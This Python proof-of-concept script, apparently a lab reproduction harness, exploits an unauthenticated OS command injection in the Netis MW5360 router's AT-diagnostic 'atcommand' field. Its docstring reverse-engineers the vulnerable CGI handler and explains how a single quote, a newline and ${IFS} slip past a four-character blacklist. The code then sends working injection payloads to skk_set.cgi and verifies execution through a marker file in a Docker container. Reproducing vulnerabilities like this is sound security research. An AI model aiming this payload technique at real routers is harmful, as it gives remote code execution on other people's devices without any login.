#!/usr/bin/env python3
"""VULN-mw5360-04 - Netis Systems MW5360 V1.0.1.7563 unauthenticated OS command
injection via the AT-diagnostic `atcommand` field (CWE-78).

Vendor /bin/netis.cgi (MIPS32-LE); POST /cgi-bin/skk_set.cgi -> skk_set
(0x419790) -> loop_set (0x4193b4).  Setter-table entry 58 (0x43b2a0,
20-byte entries) is:

    {"at_command", atCommand (0x414a0c), 0, 0, 0}

The entry is selected by a request field named `at_command`.  atCommand
(0x414a0c):

    get_form_value(params, "at_command")  (0x427958) -> atoi() must be != 0
    get_form_value(params, "atcommand")   (0x427964) -> the AT command string
    loop over every byte of atcommand and reject exactly four bytes:
        0x20 ' '   0x7c '|'   0x3b ';'   0x26 '&'
        (on hit: RunSystemCmd("echo '' > /tmp/atResult &", "/tmp/atResult"),
         return 126)
    sprintf(buf, "chat -v -s '' '%s' 'OK' '' >  /dev/%s <  /dev/%s 2>/tmp/atResult",
             atcommand, ttyUSB0/1, ttyUSB0/1)          (0x427980, call 0x414c70)
    system(buf)                                       (0x414c80)

The four-character blacklist does NOT cover the single quote, newline
(0x0a) or ${IFS}.  atcommand is wrapped in '...' by the format string, so a
single quote closes the quote, a newline ends the line, and the rest runs
as a separate shell command:

    atcommand = "'\n<cmd-with-${IFS}>\n#"

which turns the command into

    chat -v -s '' ''
    echo${IFS}PWNED>/tmp/x
    #' 'OK' '' >  /dev/ttyUSB0 <  /dev/ttyUSB0 2>/tmp/atResult

The handler is reachable without a session: skk_set.cgi is flags=1 and the
default MIB lets IGD_GetCgiHandler (0x407900) through.  The PoC sends no
Cookie and asserts routerState's login_flag is "0".

Checks (all must hold for PASS):
  1. baseline: the marker file does not exist;
  2. no session: skk_get routerState login_flag=0;
  3. control: benign atcommand=AT+CPIN? with at_command=1 creates no marker
     (also exercises the 1-second sleep inside the handler);
  4. control: the payload in atcommand but WITHOUT the at_command dispatch
     field does not reach atCommand (server answers ["-1"], no marker);
  5. control: a ';'-separated payload is rejected by the blacklist
     (loop over atcommand finds 0x3b -> no system() call, no marker);
  6. trigger: at_command=1 and atcommand="'\necho${IFS}PWNED_<nonce}>/tmp/mk_<nonce>\n#"
     creates the marker with the expected content.

Observation inside the lab container uses `docker exec` (the image publishes
only 80/tcp); that is a lab helper, documented in the report.

Usage:
    python3 poc/vuln-mw5360-04-cmdinj-atcommand.py --target http://127.0.0.1:56215
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-04-cmdinj-atcommand.py --target 127.0.0.1 --port 56215
"""
import argparse
import os
import re
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def post_skk_set(base, fields):
    payload = urllib.parse.urlencode(fields).encode()
    return http_request(
        f"{base}{SET_PATH}", method="POST",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        data=payload)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    n = nonce()
    print(f"target={base} nonce={n or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    tag = (n or "nononce").replace("-", "_")
    marker = f"/tmp/atmk_{tag}"
    marker_content = f"ATPWN_{tag}"

    checks = Checks()

    # 1) baseline
    rc, out = dexe(container, f"if [ -e {marker} ]; then echo EXISTS; else echo ABSENT; fi")
    checks.add("baseline: marker file is absent", "ABSENT" in out, f"out={out.strip()!r}")

    # 2) unauthenticated
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # 3) control: benign atcommand
    st, body = post_skk_set(base, {
        "at_command": "1", "atcommand": "AT+CPIN?",
        "app": "at", "wl_link": "0",
    })
    time.sleep(0.3)
    rc, out = dexe(container, f"if [ -e {marker} ]; then echo EXISTS; else echo ABSENT; fi")
    checks.add("control: benign atcommand=AT+CPIN? creates no marker",
               "ABSENT" in out, f"HTTP {st} body={body.strip()[:40]!r} out={out.strip()!r}")

    # 4) control: payload without at_command dispatch field
    payload = f"'\necho${{IFS}}{marker_content}>{marker}\n#"
    st, body = post_skk_set(base, {
        "atcommand": payload, "app": "at", "wl_link": "0",
    })
    time.sleep(0.3)
    rc, out = dexe(container, f"if [ -e {marker} ]; then echo EXISTS; else echo ABSENT; fi")
    checks.add("control: payload without at_command does not dispatch (no marker)",
               "ABSENT" in out, f"HTTP {st} body={body.strip()[:40]!r} out={out.strip()!r}")

    # 5) control: ';' is on the blacklist -> no system()
    st, body = post_skk_set(base, {
        "at_command": "1",
        "atcommand": f"';echo${{IFS}}{marker_content}>{marker};#",
        "app": "at", "wl_link": "0",
    })
    time.sleep(0.3)
    rc, out = dexe(container, f"if [ -e {marker} ]; then echo EXISTS; else echo ABSENT; fi")
    checks.add("control: ';'-separated payload is blocked by the blacklist (no marker)",
               "ABSENT" in out, f"HTTP {st} out={out.strip()!r}")

    # 6) trigger: quote + newline breaks out of the '...' wrapper
    st, body = post_skk_set(base, {
        "at_command": "1", "atcommand": payload,
        "app": "at", "wl_link": "0",
    })
    print(f"trigger: POST {SET_PATH} at_command=1 atcommand={payload!r} -> HTTP {st} body={body.strip()[:60]!r}")
    content = ""
    for _ in range(10):
        rc, out = dexe(container, f"cat {marker} 2>/dev/null")
        content = out
        if marker_content in content:
            break
        time.sleep(0.3)
    checks.add("trigger: OS command executed - marker written with expected content",
               marker_content in content, f"marker={marker} content={content.strip()[:80]!r}")

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = (f"unauth POST {SET_PATH} at_command=1 with atcommand=\"'\\n echo${{IFS}}{marker_content}>{marker}\\n#\" "
          f"broke out of chat '...' and reached system(): marker {marker} contains "
          f"{content.strip()[:60]!r}; benign AT+CPIN?, no-at_command and ';'-blocked controls created nothing; login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
